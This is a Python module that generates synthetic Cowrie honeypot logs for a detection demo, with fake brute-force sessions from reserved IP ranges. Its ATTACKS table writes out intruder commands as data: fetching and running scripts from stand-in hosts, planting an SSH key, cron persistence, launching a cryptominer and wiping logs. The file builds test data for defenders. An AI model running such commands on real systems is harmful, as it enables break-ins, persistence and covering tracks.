"""Deterministic generator for SYNTHETIC Cowrie logs.

Nothing here is a real attack. Every event carries "synthetic": true and the
sensor name "SYNTHETIC-sample". Source addresses come only from ranges
reserved for documentation (RFC 5737) and benchmarking (RFC 2544), so no real
network is ever shown as an attacker. Because those ranges have no location,
COUNTRY_NETS assigns made-up countries for the demo page.
"""

from __future__ import annotations

import hashlib
import json
import random
from datetime import UTC, datetime, timedelta
from pathlib import Path

SENSOR = "SYNTHETIC-sample"
SEED = 20260101
START = datetime(2026, 1, 1, tzinfo=UTC)
# How busy each day is. Uneven on purpose, so the chart has some shape.
BUSY = (1, 2, 2, 4, 3, 9, 5, 3, 2, 4, 6, 11, 5, 3)

# Made-up geography for reserved addresses. Not evidence about any country.
COUNTRY_NETS: dict[str, str] = {
    "192.0.2.0/25": "NL",
    "192.0.2.128/25": "US",
    "198.51.100.0/25": "SG",
    "198.51.100.128/25": "DE",
    "203.0.113.0/25": "BR",
    "203.0.113.128/25": "IN",
    "198.18.0.0/16": "FR",
    "198.19.0.0/16": "VN",
}
IP_PREFIXES = ("192.0.2.", "198.51.100.", "203.0.113.", "198.18.7.", "198.19.3.")

USERNAMES = ["root"] * 10 + ["admin"] * 5 + ["ubuntu"] * 3 + ["user"] * 3
USERNAMES += ["test", "test", "oracle", "postgres", "pi", "git", "deploy", "guest"]
PASSWORDS = ["123456", "password", "admin", "root", "12345678", "qwerty", "1234", "letmein"]
CLIENTS = ["SSH-2.0-Go", "SSH-2.0-libssh2_1.11.0", "SSH-2.0-OpenSSH_9.6", "SSH-2.0-PuTTY"]

# What a successful intruder types, by detection. example.com and RFC 5737
# addresses only, and the files they name do not exist.
ATTACKS: dict[str, list[list[str]]] = {
    "discovery": [
        ["uname -a", "cat /proc/cpuinfo | grep name | wc -l", "whoami"],
        ["cat /etc/os-release", "nproc", "ls -la"],
    ],
    "download": [
        ["cd /tmp; wget http://192.0.2.10/a.sh; chmod 777 a.sh; sh a.sh"],
        ["curl -fsSL http://files.example.com/b.sh -o /tmp/b", "chmod +x /tmp/b"],
        ["/bin/busybox tftp -g -r c.sh 192.0.2.10"],
    ],
    "authorized_keys": [
        ['mkdir -p ~/.ssh; echo "ssh-rsa AAAASYNTHETIC x" >> ~/.ssh/authorized_keys'],
    ],
    "cron": [
        ['(crontab -l; echo "*/5 * * * * /tmp/a.sh") | crontab -'],
        ['echo "* * * * * root /tmp/b" > /etc/cron.d/sync'],
    ],
    "miner": [
        ["nohup ./xmrig -o stratum+tcp://pool.example.com:3333 -k >/dev/null &"],
    ],
    "clearing": [
        ["history -c", "rm -f ~/.bash_history"],
        ["echo > /var/log/wtmp", "exit"],
    ],
}
HARMLESS = [["ls"], ["pwd", "ls -la", "exit"], ["whoami", "id"], ["echo ok"]]


class Generator:
    def __init__(self, seed: int = SEED) -> None:
        self.rng = random.Random(seed)
        self.events: list[dict] = []
        pool = [f"{p}{n}" for p in IP_PREFIXES for n in range(1, 255)]
        self.ips = iter(self.rng.sample(pool, len(pool)))

    def session(
        self,
        when: datetime,
        ip: str,
        *,
        failures: int = 0,
        success: bool = False,
        commands: list[str] | None = None,
        telnet: bool = False,
    ) -> None:
        rng = self.rng
        clock = when
        base = {
            "session": f"{rng.getrandbits(48):012x}",
            "protocol": "telnet" if telnet else "ssh",
            "src_ip": ip,
            "src_port": rng.randint(1024, 65535),
            "dst_ip": "192.0.2.200",
            "dst_port": 2223 if telnet else 2222,
        }

        def emit(eventid: str, message: str, **fields: object) -> None:
            nonlocal clock
            clock += timedelta(milliseconds=rng.randint(150, 2200))
            self.events.append(
                {
                    **base,
                    **fields,
                    "eventid": eventid,
                    "sensor": SENSOR,
                    "uuid": "00000000-0000-0000-0000-000000000000",
                    "timestamp": clock.strftime("%Y-%m-%dT%H:%M:%S.%fZ"),
                    "message": message,
                    "synthetic": True,
                }
            )

        emit("cowrie.session.connect", "SYNTHETIC: new connection")
        if not telnet:
            version = rng.choice(CLIENTS)
            emit("cowrie.client.version", f"Remote SSH version: {version}", version=version)
        for _ in range(failures):
            user, password = rng.choice(USERNAMES), rng.choice(PASSWORDS)
            emit(
                "cowrie.login.failed",
                f"login attempt [{user}/{password}] failed",
                username=user,
                password=password,
            )
        if success:
            emit(
                "cowrie.login.success",
                "login attempt [root/admin123] succeeded",
                username="root",
                password="admin123",  # noqa: S106 - fake login in sample data
            )
            emit("cowrie.session.params", "", arch="linux-x64-lsb")
        for command in commands or []:
            emit("cowrie.command.input", f"CMD: {command}", input=command)
        duration = int((clock - when).total_seconds() * 1000)
        emit(
            "cowrie.session.closed",
            f"Connection lost after {duration} milliseconds",
            duration_ms=duration,
        )

    def build(self) -> list[dict]:
        rng = self.rng
        for day, busy in enumerate(BUSY):

            def at() -> datetime:
                return START + timedelta(days=day, seconds=rng.randint(0, 80_000))  # noqa: B023

            # Normal noise: scans and a couple of guesses, below every threshold.
            for _ in range(8 + 3 * busy):
                self.session(
                    at(), next(self.ips), failures=rng.randint(0, 2), telnet=rng.random() < 0.3
                )
            # A few scanners come back every day and only look at the banner.
            for n in range(1 + busy // 2):
                self.session(at(), f"198.18.9.{n + 1}")
            # Somebody walks straight in and does nothing interesting.
            self.session(at(), next(self.ips), success=True, commands=rng.choice(HARMLESS))
            # Brute force that never gets in.
            for _ in range(busy):
                self.session(at(), next(self.ips), failures=rng.randint(9, 20))
            # Brute force that succeeds, then acts.
            for name in rng.sample(list(ATTACKS), k=min(len(ATTACKS), 1 + busy // 2)):
                self.session(
                    at(),
                    next(self.ips),
                    failures=rng.randint(3, 12),
                    success=True,
                    commands=rng.choice(ATTACKS[name]),
                    telnet=rng.random() < 0.15,
                )
        self.events.sort(key=lambda e: (e["timestamp"], e["session"]))
        return self.events


def generate() -> list[dict]:
    return Generator().build()


def write(path: Path) -> str:
    """Write the sample log and return its SHA-256."""
    body = "".join(json.dumps(e, separators=(",", ":")) + "\n" for e in generate())
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body, encoding="utf-8", newline="\n")
    return hashlib.sha256(body.encode()).hexdigest()
